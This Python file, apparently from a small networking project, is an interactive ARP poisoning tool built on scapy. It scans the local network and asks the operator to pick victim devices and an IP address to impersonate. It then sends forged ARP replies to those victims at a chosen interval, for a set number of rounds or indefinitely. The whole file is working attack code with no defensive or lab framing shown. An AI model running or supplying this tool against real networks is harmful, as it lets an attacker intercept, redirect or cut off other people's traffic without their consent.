from scapy.all import *
import logging
import time

import discover
from utils import print_discovered_devices, is_valid_ip


def single_target_poison_arp(who_i_pretend_to_be_IP: str, my_MAC: str, victim_MAC: str):
    arp = ARP(op=2, psrc=who_i_pretend_to_be_IP, hwsrc=my_MAC)
    ether = Ether(src=my_MAC, dst=victim_MAC)
    forged_packet = ether / arp

    # the diff between sendp and srp=send recieve packet is that sendp does not wait for
    # response and i should use it in this case since i do not await response. Compared
    # to the discovery in which i actually want to get the info of who is in the network.
    sendp(forged_packet)


def poison_arp(
    victim_MAC: list[str],
    who_i_pretend_to_be_IP: str,
    my_MAC: str,
    num_rounds: int,
    transmission_delay_s: int = 1,
):
    """
    It should be noted that the transmission delaty is per transmission rount (one round
    is on arp op=2 message to every target not between individual targets)
    """
    if num_rounds == -1:
        while True:
            for v_MAC in victim_MAC:
                single_target_poison_arp(who_i_pretend_to_be_IP, my_MAC, v_MAC)
            time.sleep(transmission_delay_s)
    else:
        while num_rounds > 0:
            for v_MAC in victim_MAC:
                single_target_poison_arp(who_i_pretend_to_be_IP, my_MAC, v_MAC)
            num_rounds -= 1
            time.sleep(transmission_delay_s)


def arp_attack():
    logger = logging.getLogger(__name__)

    devices = discover.discover_devices()
    print_discovered_devices(devices)

    # Get targets by number
    while True:
        target_nums_input: str = input(
            "Which devices to target?\n\tcomma separated; no spaces; e.g. 0,3,4\n> "
        )
        try:
            target_nums: list[int] = list(map(int, target_nums_input.split(",")))
        # TODO: Use the actual Exception that int would throw
        except Exception:
            print("Invalid targets.")
            logger.exception(f"User provided invalid targets: {target_nums_input}")
            continue
        if len(target_nums) == 0:
            print("No target selected.")
            logger.warning(f"User provided invalid targets: {target_nums_input}")
            continue

        flag = True
        for target_num in target_nums:
            if not 0 <= target_num <= (len(devices) - 1):
                flag = False
                break
        if not flag:
            print("One or more of the specified devices does not exist")
            logger.warning("User specified one or more devices that do not exist")
            continue

        logger.info(f"User chose targets: {target_nums}.")
        break

    # Get the MACs of the targets
    victim_MAC: list[str] = []
    for target_num in target_nums:
        if 0 <= target_num <= len(devices) - 1:
            victim_MAC.append(devices[target_num]["MAC"])

    # Get the IP address that the user wants to impersonate
    while True:
        who_i_pretend_to_be_IP = input("Who do you pretend to be (IP)?\n> ")
        if not is_valid_ip(who_i_pretend_to_be_IP):
            print("Invalid IP.")
            logger.warning(
                f"User provided invalid IP for who_i_pretend_to_be_IP: {who_i_pretend_to_be_IP}"
            )
            continue
        break

    # Get the delay between rounds
    while True:
        try:
            transmission_delay = int(
                input("Transmission delay between rounds\n\tseconds; int value\n> ")
            )
        except Exception as e:
            print("Invalid delay.")
            logger.exception(f"User provided invalid transmission delay")
            continue
        if transmission_delay <= 0:
            print("Invalid delay.")
            logger.warning(
                f"User provided invalid transmission delay: {transmission_delay}"
            )
            continue
        break

    # Get the number of transmission rounds
    while True:
        try:
            num_rounds = int(
                input("How many rounds?\n\t-1 if you want to poison indefinitely.\n> ")
            )
        except Exception as e:
            print("Invalid number of rounds.")
            logger.exception("User provided invalid number of rounds")
            continue
        if num_rounds < 0 and num_rounds != -1:
            print("Invalid number of rounds. Must be int >= 0")
            logger.warning("User provided invalid number of rounds")
            continue
        break

    # Use the MAC of the interface scapy will actually transmit on not the
    # host's hardware MAC (getnode() from sockets returns an int for the wrong interface)
    my_MAC = get_if_hwaddr(conf.iface)

    logger.info(
        f"Starting ARP poisoning with config: victim_MAC={victim_MAC}, who_i_pretend_to_be_IP={who_i_pretend_to_be_IP}, my_MAC={my_MAC}, transmission_delay_s={transmission_delay}, num_rounds={num_rounds}"
    )
    poison_arp(
        victim_MAC,
        who_i_pretend_to_be_IP,
        my_MAC,
        num_rounds,
        transmission_delay,
    )
    logger.info("Finished ARP poisoning")
